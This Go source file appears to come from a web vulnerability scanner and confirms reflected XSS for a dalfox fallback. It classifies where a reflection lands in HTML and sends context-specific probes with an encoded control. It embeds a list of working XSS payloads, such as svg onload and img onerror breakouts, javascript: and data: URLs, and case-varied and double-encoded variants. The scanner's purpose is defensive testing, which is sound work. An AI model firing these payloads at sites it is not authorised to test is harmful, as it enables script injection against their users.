// Package integrations — dalfox_xss.go: embedded reflected-XSS
// corroboration for the dalfox fallback (internal/integrations/dalfox.go).
//
// Corroboration contract (CONFIRMED tier):
//
// A finding is CONFIRMED (High severity / High confidence, no
// needs-review bundle — the tier internal/scoring's confirmedForGrade
// lets drive the aggregate grade) only when ALL of these hold for one
// parameter:
//
//  1. Baseline: a benign unique marker value reflects verbatim and its
//     reflection context is classified (see classifyDalfoxReflectionContext).
//  2. Probes: at least two DISTINCT context-appropriate payloads from
//     the family for that context reflect unencoded in the expected
//     context (primary + a second independent signal: a different
//     payload construction, a case/whitespace variant, or a
//     double-encoding variant that a double-decoding sink renders raw).
//  3. Control: an encoded/neutralized variant of the primary payload
//     (HTML-entity encoded; an inert https URL for URL-attribute
//     contexts, where the payload carries no markup to encode) was
//     actually requested and its response does NOT contain any reflected
//     probe payload raw. That proves the sink is not merely echoing the
//     probe strings back from page chrome and that markup-bearing
//     reflection is specific to the raw forms.
//
// Anything weaker — a single reflected payload, a reflected baseline
// with no probe, a missing/failed control, an unclassifiable context —
// stays a CANDIDATE (Medium/Medium, exactly the pre-corroboration
// embedded-dalfox finding shape) or produces no finding. Single-payload
// reflection therefore never drives the grade on its own.
//
// Context classification is deliberately dependency-free: it looks at
// up to 400 bytes before the first marker occurrence and decides
// body vs attribute (double/single/unquoted) vs URL attribute
// (href/src/action/formaction) vs JS string (script block or event
// handler attribute) vs raw script vs HTML comment by scanning the
// HTML around the marker. Limits (documented, accepted): first
// occurrence only; no DOM parsing, so SVG/MathML foreign content,
// CDATA, template literals with ${} nesting, JS regex literals, and
// quotes inside JS comments/regexes can misclassify; attribute quote
// detection takes the first character after '='; 400-byte lookback.
// Misclassification degrades to candidate tier or a missed family, never
// to a fabricated confirmed finding, because confirmation also needs
// two payloads reflecting in the classified context.
package integrations

import (
	"fmt"
	"strings"
	"time"

	"github.com/Marwanmorsy999/anpu/pkg/models"
)

// Reflection contexts returned by classifyDalfoxReflectionContext.
const (
	dalfoxCtxElement        = "element-content"
	dalfoxCtxAttrDouble     = "attribute-double"
	dalfoxCtxAttrSingle     = "attribute-single"
	dalfoxCtxAttrUnquoted   = "attribute-unquoted"
	dalfoxCtxURLDouble      = "url-attribute-double"
	dalfoxCtxURLSingle      = "url-attribute-single"
	dalfoxCtxURLUnquoted    = "url-attribute-unquoted"
	dalfoxCtxJSDouble       = "js-string-double"
	dalfoxCtxJSSingle       = "js-string-single"
	dalfoxCtxJSBacktick     = "js-string-backtick"
	dalfoxCtxScript         = "script"
	dalfoxCtxJSAttrDouble   = "js-attribute-double"
	dalfoxCtxJSAttrSingle   = "js-attribute-single"
	dalfoxCtxJSAttrUnquoted = "js-attribute-unquoted"
	dalfoxCtxComment        = "html-comment"
	dalfoxCtxTag            = "tag"
	dalfoxCtxUnknown        = "unknown"
)

// dalfoxMaxParamsPerTarget bounds embedded-fallback parameters tested
// per target URL (sorted by name, deterministic). The Active engine
// still tests every parameter vector individually; this cap only
// bounds the dalfox embedded corroboration matrix.
const dalfoxMaxParamsPerTarget = 3

// dalfoxMaxMinedParamsPerPage bounds corroboration attempts per mined
// page (first reflected canaries in miningParams order).
const dalfoxMaxMinedParamsPerPage = 3

// dalfoxCorroborated is the pure confirmation predicate (unit-tested
// without HTTP). distinctSignals counts distinct probe roles
// (primary/second/variant/double-encoded) reflected unencoded in the
// expected context; confirmation needs at least two.
func dalfoxCorroborated(baselineReflected bool, baselineContext string, distinctSignals int, controlAttempted, controlClean bool) bool {
	if !baselineReflected || distinctSignals < 2 || !controlAttempted || !controlClean {
		return false
	}
	return dalfoxConfirmableContext(baselineContext)
}

// dalfoxConfirmableContext reports whether a baseline context can ever
// support a confirmed finding. Comment/tag/unknown reflections are
// candidate-only (or no finding): markup there is not executed by a
// browser as HTML/JS/URL in the classified position.
func dalfoxConfirmableContext(ctx string) bool {
	switch ctx {
	case dalfoxCtxElement,
		dalfoxCtxAttrDouble, dalfoxCtxAttrSingle, dalfoxCtxAttrUnquoted,
		dalfoxCtxURLDouble, dalfoxCtxURLSingle, dalfoxCtxURLUnquoted,
		dalfoxCtxJSDouble, dalfoxCtxJSSingle, dalfoxCtxJSBacktick,
		dalfoxCtxScript,
		dalfoxCtxJSAttrDouble, dalfoxCtxJSAttrSingle, dalfoxCtxJSAttrUnquoted:
		return true
	}
	return false
}

// scanJSStringQuote returns the quote byte (' " or `) a JS snippet ends
// inside, or 0 when it ends in code. Backslash escapes inside strings
// and // / /* */ comments are skipped. Regex literals are not modelled
// (documented limit): a quote inside a regex can flip the state.
func scanJSStringQuote(s string) byte {
	var state byte
	for i := 0; i < len(s); i++ {
		c := s[i]
		if state == 0 {
			if c == '/' && i+1 < len(s) && s[i+1] == '/' {
				for i < len(s) && s[i] != '\n' {
					i++
				}
				continue
			}
			if c == '/' && i+1 < len(s) && s[i+1] == '*' {
				i += 2
				for i+1 < len(s) && !(s[i] == '*' && s[i+1] == '/') {
					i++
				}
				i++ // land on the closing slash; loop increment moves past
				continue
			}
			if c == '"' || c == '\'' || c == '`' {
				state = c
			}
			continue
		}
		if c == '\\' {
			i++ // skip escaped char
			continue
		}
		if c == state {
			state = 0
		}
	}
	return state
}

func dalfoxJSContextForQuote(q byte) string {
	switch q {
	case '"':
		return dalfoxCtxJSDouble
	case '\'':
		return dalfoxCtxJSSingle
	case '`':
		return dalfoxCtxJSBacktick
	}
	return dalfoxCtxUnknown
}

// dalfoxCurrentAttr scans an unterminated tag (from '<' to the marker)
// and returns the attribute whose value contains the end of tag: its
// lowercased name, opening quote (0 when unquoted), and the value text
// before the marker. inAttr is false when the marker sits in tag-name
// or between-attributes position. Quoted values may contain '=' and
// spaces; unquoted values end at whitespace.
func dalfoxCurrentAttr(tag string) (attr string, quote byte, value string, inAttr bool) {
	i := 1 // skip '<'
	// Tag name.
	for i < len(tag) && tag[i] != ' ' && tag[i] != '\t' && tag[i] != '\n' && tag[i] != '\r' && tag[i] != '/' {
		i++
	}
	for i < len(tag) {
		for i < len(tag) && (tag[i] == ' ' || tag[i] == '\t' || tag[i] == '\n' || tag[i] == '\r' || tag[i] == '/') {
			i++
		}
		if i >= len(tag) {
			return "", 0, "", false
		}
		nameStart := i
		for i < len(tag) && tag[i] != '=' && tag[i] != ' ' && tag[i] != '\t' && tag[i] != '\n' && tag[i] != '\r' {
			i++
		}
		name := tag[nameStart:i]
		for i < len(tag) && (tag[i] == ' ' || tag[i] == '\t' || tag[i] == '\n' || tag[i] == '\r') {
			i++
		}
		if i >= len(tag) {
			return "", 0, "", false // marker in attribute-name position
		}
		if tag[i] != '=' {
			continue // valueless attribute; parse the next one
		}
		i++
		for i < len(tag) && (tag[i] == ' ' || tag[i] == '\t' || tag[i] == '\n' || tag[i] == '\r') {
			i++
		}
		if i >= len(tag) {
			return name, 0, "", true // marker starts an unquoted value
		}
		if tag[i] == '"' || tag[i] == '\'' {
			q := tag[i]
			vstart := i + 1
			j := vstart
			for j < len(tag) && tag[j] != q {
				j++
			}
			if j >= len(tag) {
				return name, q, tag[vstart:], true // unterminated: marker inside
			}
			i = j + 1 // value closed; continue with next attribute
			continue
		}
		vstart := i
		for i < len(tag) && tag[i] != ' ' && tag[i] != '\t' && tag[i] != '\n' && tag[i] != '\r' {
			i++
		}
		if i >= len(tag) {
			return name, 0, tag[vstart:], true // marker inside unquoted value
		}
	}
	return "", 0, "", false
}

// classifyDalfoxReflectionContext classifies where markerLower sits in
// bodyLower (both must already be lowercased). It inspects up to 400
// bytes before the first marker occurrence. See the file header for
// the classifier limits.
func classifyDalfoxReflectionContext(bodyLower, markerLower string) string {
	idx := strings.Index(bodyLower, markerLower)
	if idx < 0 || markerLower == "" {
		return dalfoxCtxUnknown
	}
	start := idx - 400
	if start < 0 {
		start = 0
	}
	before := bodyLower[start:idx]

	// HTML comment: last <!-- newer than last -->.
	if strings.LastIndex(before, "<!--") > strings.LastIndex(before, "-->") {
		return dalfoxCtxComment
	}

	// Inside a tag (a '<' with no later '>') the marker is in tag
	// position: an attribute value (possibly a URL attribute, or JS
	// code/string inside an event handler attribute) or tag position.
	// A small tag scanner (not a last-'=' guess, which misreads '='
	// inside a quoted value such as onclick="q=MARKER") finds the
	// attribute whose value contains the marker.
	if lastLT, lastGT := strings.LastIndex(before, "<"), strings.LastIndex(before, ">"); lastLT > lastGT {
		attr, quote, value, inAttr := dalfoxCurrentAttr(before[lastLT:])
		if !inAttr {
			return dalfoxCtxTag
		}
		suffix := "unquoted"
		if quote == '"' {
			suffix = "double"
		} else if quote == '\'' {
			suffix = "single"
		}
		if strings.HasPrefix(attr, "on") {
			if jsq := scanJSStringQuote(value); jsq != 0 {
				return dalfoxJSContextForQuote(jsq)
			}
			return "js-attribute-" + suffix
		}
		if attr == "href" || attr == "src" || attr == "action" || attr == "formaction" {
			return "url-attribute-" + suffix
		}
		return "attribute-" + suffix
	}

	// Inside a <script> block (opening tag newer than any close):
	// JS string state at the marker decides string vs raw code.
	if open, close := strings.LastIndex(before, "<script"), strings.LastIndex(before, "</script"); open > close {
		content := before
		if gt := strings.Index(before[open:], ">"); gt >= 0 {
			content = before[open+gt+1:]
		}
		if jsq := scanJSStringQuote(content); jsq != 0 {
			return dalfoxJSContextForQuote(jsq)
		}
		return dalfoxCtxScript
	}

	return dalfoxCtxElement
}

// dalfoxProbe is one context-appropriate payload. Payload is sent as
// the parameter value (transport URL-encoding is applied by
// url.Values on the client and decoded once by the server — that
// standard decode is part of every probe). detectLower is the literal
// payload lowercased; allowed lists probe-response contexts that
// count as "reflected in the expected context".
type dalfoxProbe struct {
	Role    string // primary | second | variant | double-encoded
	Name    string
	Payload string
	detect  string
	allowed []string
}

func (p dalfoxProbe) reflectedInContext(bodyLower string) bool {
	idx := strings.Index(bodyLower, p.detect)
	if idx < 0 {
		return false
	}
	if len(p.allowed) == 0 {
		return true
	}
	ctx := classifyDalfoxReflectionContext(bodyLower, p.detect)
	for _, a := range p.allowed {
		if ctx == a {
			return true
		}
	}
	return false
}

// dalfoxProbeTemplates are payload templates per family, with TOKEN
// replaced by a per-probe unique token. Families: html-body,
// html-attribute (per quote), js-string (per quote), script-raw,
// js-attribute (event handler code), url-attribute. The
// double-encoded probe is derived from the primary at build time.
var dalfoxTemplates = map[string][]struct{ role, name, tmpl string }{
	"html-body": {
		{"primary", "svg-onload", "<svg/onload=alert(1)>TOKEN"},
		{"second", "img-onerror", "<img src=x onerror=alert(1)>TOKEN"},
		{"variant", "svg-tab-space", "<svg\t/onload = alert(1)>TOKEN"},
	},
	"script-raw": {
		{"primary", "script-breakout-svg", "</script><svg/onload=alert(1)>TOKEN"},
		{"second", "code-alert", ";alert(1);//TOKEN"},
		{"variant", "script-breakout-case", "</ScRiPt><svg/onload=alert(1)>TOKEN"},
	},
	"url-attribute": {
		{"primary", "javascript-scheme", "javascript:alert(1)//TOKEN"},
		{"second", "data-text-html", "data:text/html,<svg/onload=alert(1)>TOKEN"},
		{"variant", "scheme-case", "JaVaScRiPt:alert(1)//TOKEN"},
	},
}

func dalfoxAttrTemplates(q string) []struct{ role, name, tmpl string } {
	return []struct{ role, name, tmpl string }{
		{"primary", "attr-breakout-svg", q + "><svg/onload=alert(1)>TOKEN"},
		{"second", "attr-event-handler", q + " onfocus=alert(1) autofocus=" + q + "TOKEN"},
		{"variant", "attr-breakout-img", q + " ><img src=x onerror=alert(1)>TOKEN"},
	}
}

func dalfoxAttrUnquotedTemplates() []struct{ role, name, tmpl string } {
	return []struct{ role, name, tmpl string }{
		{"primary", "attr-breakout-svg", "><svg/onload=alert(1)>TOKEN"},
		{"second", "attr-breakout-img", "><img src=x onerror=alert(1)>TOKEN"},
		{"variant", "attr-case-space", "><SVG/onload = alert(1)>TOKEN"},
	}
}

func dalfoxJSTemplates(q string) []struct{ role, name, tmpl string } {
	return []struct{ role, name, tmpl string }{
		{"primary", "js-string-breakout", q + ";alert(1);//TOKEN"},
		{"second", "script-breakout-svg", "</script><svg/onload=alert(1)>TOKEN"},
		{"variant", "js-string-space", q + " ; alert(1) ; //TOKEN"},
	}
}

func dalfoxJSAttrTemplates() []struct{ role, name, tmpl string } {
	return []struct{ role, name, tmpl string }{
		{"primary", "event-code-alert", ";alert(1);//TOKEN"},
		{"second", "event-comma-alert", ",alert(1),x='TOKEN"},
		{"variant", "event-block-comment", ";alert(1)/*TOKEN*/"},
	}
}

// dalfoxProbesForContext builds the probe matrix for a baseline
// context. tokenFor must return a distinct token per call. The
// returned slice order is primary, second, variant, double-encoded.
func dalfoxProbesForContext(ctx string, tokenFor func(role string) string) ([]dalfoxProbe, bool) {
	var templates []struct{ role, name, tmpl string }
	var allowed []string
	switch ctx {
	case dalfoxCtxElement:
		templates = dalfoxTemplates["html-body"]
		allowed = []string{dalfoxCtxElement}
	case dalfoxCtxAttrDouble:
		templates = dalfoxAttrTemplates(`"`)
		allowed = []string{dalfoxCtxAttrDouble, dalfoxCtxElement}
	case dalfoxCtxAttrSingle:
		templates = dalfoxAttrTemplates(`'`)
		allowed = []string{dalfoxCtxAttrSingle, dalfoxCtxElement}
	case dalfoxCtxAttrUnquoted:
		templates = dalfoxAttrUnquotedTemplates()
		allowed = []string{dalfoxCtxAttrUnquoted, dalfoxCtxElement}
	case dalfoxCtxURLDouble, dalfoxCtxURLSingle, dalfoxCtxURLUnquoted:
		templates = dalfoxTemplates["url-attribute"]
		allowed = []string{dalfoxCtxURLDouble, dalfoxCtxURLSingle, dalfoxCtxURLUnquoted}
	case dalfoxCtxJSDouble:
		templates = dalfoxJSTemplates(`"`)
		allowed = []string{dalfoxCtxJSDouble, dalfoxCtxJSSingle, dalfoxCtxJSBacktick, dalfoxCtxScript}
	case dalfoxCtxJSSingle:
		templates = dalfoxJSTemplates(`'`)
		allowed = []string{dalfoxCtxJSSingle, dalfoxCtxJSDouble, dalfoxCtxJSBacktick, dalfoxCtxScript}
	case dalfoxCtxJSBacktick:
		templates = dalfoxJSTemplates("`")
		allowed = []string{dalfoxCtxJSBacktick, dalfoxCtxJSDouble, dalfoxCtxJSSingle, dalfoxCtxScript}
	case dalfoxCtxScript:
		templates = dalfoxTemplates["script-raw"]
		allowed = []string{dalfoxCtxScript, dalfoxCtxJSDouble, dalfoxCtxJSSingle, dalfoxCtxJSBacktick}
	case dalfoxCtxJSAttrDouble, dalfoxCtxJSAttrSingle, dalfoxCtxJSAttrUnquoted:
		templates = dalfoxJSAttrTemplates()
		allowed = []string{dalfoxCtxJSAttrDouble, dalfoxCtxJSAttrSingle, dalfoxCtxJSAttrUnquoted}
	default:
		return nil, false
	}
	var probes []dalfoxProbe
	for _, t := range templates {
		payload := strings.ReplaceAll(t.tmpl, "TOKEN", tokenFor(t.role))
		probes = append(probes, dalfoxProbe{
			Role: t.role, Name: t.name, Payload: payload,
			detect: strings.ToLower(payload), allowed: allowed,
		})
	}
	// Double-encoding variant, derived from the primary: the literal
	// percent-encoded form is sent as the value. A sink that decodes
	// twice renders the raw primary payload (detect = primary raw);
	// a normal single-decoding sink reflects harmless %XX text, so
	// this probe simply misses there. It never counts unless the raw
	// payload actually appears.
	primary := probes[0]
	probes = append(probes, dalfoxProbe{
		Role: "double-encoded", Name: primary.Name + "-double-encoded",
		Payload: dalfoxDoubleEncode(primary.Payload),
		detect:  primary.detect, allowed: primary.allowed,
	})
	return probes, true
}

// dalfoxDoubleEncode percent-encodes markup-significant characters so
// the result is the literal double-encoded form of payload.
func dalfoxDoubleEncode(payload string) string {
	r := strings.NewReplacer(
		"<", "%3C", ">", "%3E", `"`, "%22", "'", "%27", "`", "%60", ":", "%3A",
	)
	return r.Replace(payload)
}

// dalfoxEntityEncode HTML-entity encodes payload (simultaneous
// replacer: generated entities are not re-encoded).
func dalfoxEntityEncode(payload string) string {
	r := strings.NewReplacer(
		"&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&#39;",
	)
	return r.Replace(payload)
}

// dalfoxControlValue builds the neutralized control for a context:
// the HTML-entity encoded primary payload, except URL-attribute
// contexts where the primary carries no markup to encode — there an
// inert https URL is used instead (it must not reflect executably and
// must not contain any probe payload). Control tokens stay distinct
// from probe tokens via tokenFor.
func dalfoxControlValue(ctx string, primary dalfoxProbe, tokenFor func(role string) string) string {
	if strings.HasPrefix(ctx, "url-attribute") {
		return "https://example.invalid/" + tokenFor("control")
	}
	return dalfoxEntityEncode(primary.Payload)
}

func dalfoxToken(prefix string) string {
	return fmt.Sprintf("%s%d", prefix, time.Now().UnixNano())
}

// embeddedXSSCorroboratedFinding builds the CONFIRMED finding: High
// severity / High confidence with no needs-review bundle, so scoring
// counts it as confirmedForGrade. Evidence records the baseline
// context, the distinct reflected probe names, and the clean control.
func embeddedXSSCorroboratedFinding(target, url, param, baselineMarker, baselineContext string, reflected []dalfoxProbe, controlDesc string, mined bool) models.Finding {
	names := make([]string, len(reflected))
	payloads := make([]string, len(reflected))
	for i, p := range reflected {
		names[i] = p.Role + ":" + p.Name
		payloads[i] = p.Payload
	}
	title := fmt.Sprintf("Reflected XSS confirmed at %s (embedded dalfox)", url)
	if mined && param != "" {
		title = fmt.Sprintf("Reflected XSS confirmed in mined parameter %q at %s (embedded dalfox)", param, url)
	}
	observed := fmt.Sprintf(
		"baseline marker %q reflected in %s context; %d distinct payloads reflected unencoded in context (%s); %s",
		baselineMarker, baselineContext, len(reflected), strings.Join(names, ", "), controlDesc)
	return models.Finding{
		ID:              fmt.Sprintf("dalfox-embed-xss-%d", time.Now().UnixNano()),
		Title:           title,
		Description:     "Embedded dalfox fallback corroborated reflected XSS: a benign baseline marker reflected in a classified HTML/JS/URL context, two or more distinct context-appropriate payloads reflected unencoded in that context, and an encoded/inert control did not reflect executably. This meets ANPU's corroboration contract for a confirmed finding.",
		Severity:        models.SeverityHigh,
		Confidence:      models.ConfidenceHigh,
		Category:        models.CategoryVulnerability,
		CWE:             "CWE-79",
		Target:          target,
		URL:             url,
		Parameter:       param,
		Evidence:        models.Evidence{Observed: observed, Location: "dalfox-embedded corroborated reflection", RequestSummary: "GET " + url + " (payloads: " + strings.Join(payloads, " | ") + ")"},
		Source:          models.SourceDalfox,
		DetectionMethod: "embedded dalfox corroborated reflection check (baseline + encoded control + second independent signal)",
		Impact:          "An attacker can execute JavaScript in victims' browsers: session theft, defacement, or phishing on the trusted origin.",
		Remediation:     "Encode output for its context, validate input, and deploy a nonce-based Content-Security-Policy without 'unsafe-inline'.",
		References:      []string{"https://owasp.org/www-community/attacks/xss/"},
		FirstSeen:       time.Now(),
	}
}
